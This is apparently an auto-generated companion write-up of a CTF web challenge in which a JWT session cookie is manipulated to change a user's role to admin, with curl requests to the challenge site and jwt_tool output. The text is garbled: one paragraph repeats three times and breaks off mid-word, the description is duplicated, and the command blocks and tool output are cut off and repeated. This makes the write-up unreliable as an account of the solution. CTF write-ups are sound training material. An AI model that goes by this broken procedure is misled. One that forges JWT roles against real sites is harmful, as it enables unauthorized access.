# Thunderstorm of Hail and Fire

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-C5A7CBA404D1B0FD`
> Repository: Dvd848/CTFs
> Original path: 2023_BasmachAlpha/7_Thunderstorm_of_hail_and_fire.md
> Source: https://github.com/Dvd848/CTFs/blob/eaad41f2cb9679fd9be8ce6ab36018ec48008228/2023_BasmachAlpha/7_Thunderstorm_of_hail_and_fire.md
> License: not stated
> Validation: unverified
> Verification: imported
> Category: web_exploitation

**Category:** `web_exploitation`
**Subcategory:** `jwt`
**Platform:** 2023 BasmachAlpha
**Difficulty:** 

## Description

“Then the Lord said to Moses, ‘Stretch out your hand toward heaven, that there may be hail in all the land of Egypt—on man, on beast, and on every herb of the field, throughout the land of Egypt.’ And Moses stretched out his rod toward heaven; and the Lord sent thunder and hail, and fire darted to the ground. And the Lord rained hail on the land of Egypt” (Exodus 9:22-23). Have you ever wondered what lies beneath the ice? Our application has secrets waiting to be uncovered. Keep a sharp eye and don't be afraid, you may find something that will warm your heart. So grab a hot chocolate and some cookies, and dive into the unknown! A website was attached.

## Concept

“Then the Lord said to Moses, ‘Stretch out your hand toward heaven, that there may be hail in all the land of Egypt—on man, on beast, and on every herb of the field, throughout the land of Egypt.’ And Moses stretched out his rod toward heaven; and the Lord sent thunder and hail, and fire darted to the ground. And the Lord rained hail on the land of Egypt” (Exodus 9:22-23). Have you ever wondered what lies beneath the ice? Our application has secrets waiting to be uncovered. Keep a sharp eye and don't be afraid, you may find something that will warm your heart. So grab a hot chocolate and some cookies, and dive into the unknown! A website was attached.

## Objective

Reproduce the documented solution for Thunderstorm of Hail and Fire and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- Solution
- Solution (command 2)
- Solution (command 3)

## Tools

curl, python

## Phases

### exploitation: Solution

We visit the provided link and arrive to the *Arendelle* website (the kingdom from Disney's *Frozen* series). We can sign up with a username and password, receiving the following cookie in the process: Once logged in, we can try to access the "Control Panel" via a link in the header, but it is blocked with the following message: Clearly we need to find a way to access this page. The cookie we received earlier is a Json Web Token (JWT): We can see that the role is "user", we probably want to chan

```bash
┌──(user@kali)-[/media/sf_CTFs/basmach/Thunderstorm_of_hail_and_fire]
└─$ curl 'https://arendelle.plagues-of-egypt.com/register' -H 'Content-Type: application/x-www-form-urlencoded' --data-raw 'username=test&password=<REDACTED_SECRET>' -v -s 2>&1 | grep Cookie
< Set-Cookie: auth=eyJ0eXAiOiJKV1QiLCJhbGciOiJIUzI1NiJ9.eyJ1c2VybmFtZSI6InRlc3QiLCJyb2xlIjoidXNlciIsImNyZWF0ZWRBdCI6MTY4MTI5ODg3OH0.Uyo8lLg_UYGRWmfDFQpPivz3qSO-tJI0UXrzD35fSkI; Path=/
```

**Expected:** Sadly, you don't have permissions to get here
...
┌──(user@kali)-[/media/sf_CTFs/basmach/Thunderstorm_of_hail_and_fire]
└─$ python3 ~/utils/web/jwt_tool/jwt_tool.py eyJ0eXAiOiJKV1QiLCJhbGciOiJIUzI1NiJ9.eyJ1c2VybmFtZSI6InRlc3QiLCJyb2xlIjoidXNlciIsImNyZWF0ZWRBdCI6MTY4MTI5ODg3OH0.Uyo8lLg_UYGRWmfDFQpPivz3qSO-tJI0UXrzD35fSkI

        \   \        \         \          \                    \
   \__   |   |  \     |\__    __| \__    __|                    |
         |   |   \    |      |          |       \         \     |
         |        \   |      |          |    __  \     __  \    |
  \      |      _     |      |          |   |     |   |     |   |
   |     |     / \    |      |          |   |     |   |     |   |
\        |    /   \   |      |          |\        |\        |   |
 \______/ \__/     \__|   \__|      \__| \______/  \______/ \__|
 Version 2.2.6                \______|             @ticarpi

Original JWT:

=====================
Decoded Token Values:
=====================

Token header values:
[+] typ = "JWT"
[+] alg = "HS256"

To
...
┌──(user@kali)-[/media/sf_CTFs/basmach/Thunderstorm_of_hail_and_fire]
└─$ python3 ~/utils/web/jwt_tool/jwt_tool.py eyJ0eXAiOiJKV1QiLCJhbGciOiJIUz

### exploitation: Solution (command 2)

We visit the provided link and arrive to the *Arendelle* website (the kingdom from Disney's *Frozen* series). We can sign up with a username and password, receiving the following cookie in the process: Once logged in, we can try to access the "Control Panel" via a link in the header, but it is blocked with the following message: Clearly we need to find a way to access this page. The cookie we received earlier is a Json Web Token (JWT): We can see that the role is "user", we probably want to chan

Documented artifact:

**Expected:** Sadly, you don't have permissions to get here
...
┌──(user@kali)-[/media/sf_CTFs/basmach/Thunderstorm_of_hail_and_fire]
└─$ python3 ~/utils/web/jwt_tool/jwt_tool.py eyJ0eXAiOiJKV1QiLCJhbGciOiJIUzI1NiJ9.eyJ1c2VybmFtZSI6InRlc3QiLCJyb2xlIjoidXNlciIsImNyZWF0ZWRBdCI6MTY4MTI5ODg3OH0.Uyo8lLg_UYGRWmfDFQpPivz3qSO-tJI0UXrzD35fSkI

        \   \        \         \          \                    \
   \__   |   |  \     |\__    __| \__    __|                    |
         |   |   \    |      |          |       \         \     |
         |        \   |      |          |    __  \     __  \    |
  \      |      _     |      |          |   |     |   |     |   |
   |     |     / \    |      |          |   |     |   |     |   |
\        |    /   \   |      |          |\        |\        |   |
 \______/ \__/     \__|   \__|      \__| \______/  \______/ \__|
 Version 2.2.6                \______|             @ticarpi

Original JWT:

=====================
Decoded Token Values:
=====================

Token header values:
[+] typ = "JWT"
[+] alg = "HS256"

To
...
┌──(user@kali)-[/media/sf_CTFs/basmach/Thunderstorm_of_hail_and_fire]
└─$ python3 ~/utils/web/jwt_tool/jwt_tool.py eyJ0eXAiOiJKV1QiLCJhbGciOiJIUz

### exploitation: Solution (command 3)

We visit the provided link and arrive to the *Arendelle* website (the kingdom from Disney's *Frozen* series). We can sign up with a username and password, receiving the following cookie in the process: Once logged in, we can try to access the "Control Panel" via a link in the header, but it is blocked with the following message: Clearly we need to find a way to access this page. The cookie we received earlier is a Json Web Token (JWT): We can see that the role is "user", we probably want to chan

```bash
┌──(user@kali)-[/media/sf_CTFs/basmach/Thunderstorm_of_hail_and_fire]
└─$ curl https://arendelle.plagues-of-egypt.com/logs

    Arendelle
    

    

+----------+-------+---------------+
| username | role  | createdAt     |
+----------+-------+---------------+
| Yogev    | user  | 1680642000000 |
+----------+-------+---------------+
| Anna     | user  | 1386280800000 |
+----------+-------+---------------+
| Jordi    | user  | 1681333200000 |
+----------+-------+---------------+
| Idan     | user  | 1680642000000 |
+----------+-------+---------------+
| Aviv     | user  | 1681333200000 |
+----------+-------+---------------+
| Tal      | user  | 1681333200000 |
+----------+-------+---------------+
| Moses    | user  | undefined     |
+----------+-------+---------------+
| Olaf     | user  | 1386280800000 |
+----------+-------+---------------+
| Amit     | user  | 1680642000000 |
+----------+-------+---------------+
| Elsa     | admin | 1386280800000 |
+----------+-------+---------------+
| Tomer    | user  | 1681333200000 |
+----------+-------+---------------+
| Kristoff | user  | 1386280800000 |
+----------+-------+---------------+
```

**Expected:** Sadly, you don't have permissions to get here
...
┌──(user@kali)-[/media/sf_CTFs/basmach/Thunderstorm_of_hail_and_fire]
└─$ python3 ~/utils/web/jwt_tool/jwt_tool.py eyJ0eXAiOiJKV1QiLCJhbGciOiJIUzI1NiJ9.eyJ1c2VybmFtZSI6InRlc3QiLCJyb2xlIjoidXNlciIsImNyZWF0ZWRBdCI6MTY4MTI5ODg3OH0.Uyo8lLg_UYGRWmfDFQpPivz3qSO-tJI0UXrzD35fSkI

        \   \        \         \          \                    \
   \__   |   |  \     |\__    __| \__    __|                    |
         |   |   \    |      |          |       \         \     |
         |        \   |      |          |    __  \     __  \    |
  \      |      _     |      |          |   |     |   |     |   |
   |     |     / \    |      |          |   |     |   |     |   |
\        |    /   \   |      |          |\        |\        |   |
 \______/ \__/     \__|   \__|      \__| \______/  \______/ \__|
 Version 2.2.6                \______|             @ticarpi

Original JWT:

=====================
Decoded Token Values:
=====================

Token header values:
[+] typ = "JWT"
[+] alg = "HS256"

To
...
┌──(user@kali)-[/media/sf_CTFs/basmach/Thunderstorm_of_hail_and_fire]
└─$ python3 ~/utils/web/jwt_tool/jwt_tool.py eyJ0eXAiOiJKV1QiLCJhbGciOiJIUz

## Source

- Repository: `Dvd848/CTFs`
- Path: `2023_BasmachAlpha/7_Thunderstorm_of_hail_and_fire.md`
- Commit: `eaad41f2cb9679fd9be8ce6ab36018ec48008228`
- URL: https://github.com/Dvd848/CTFs/blob/eaad41f2cb9679fd9be8ce6ab36018ec48008228/2023_BasmachAlpha/7_Thunderstorm_of_hail_and_fire.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
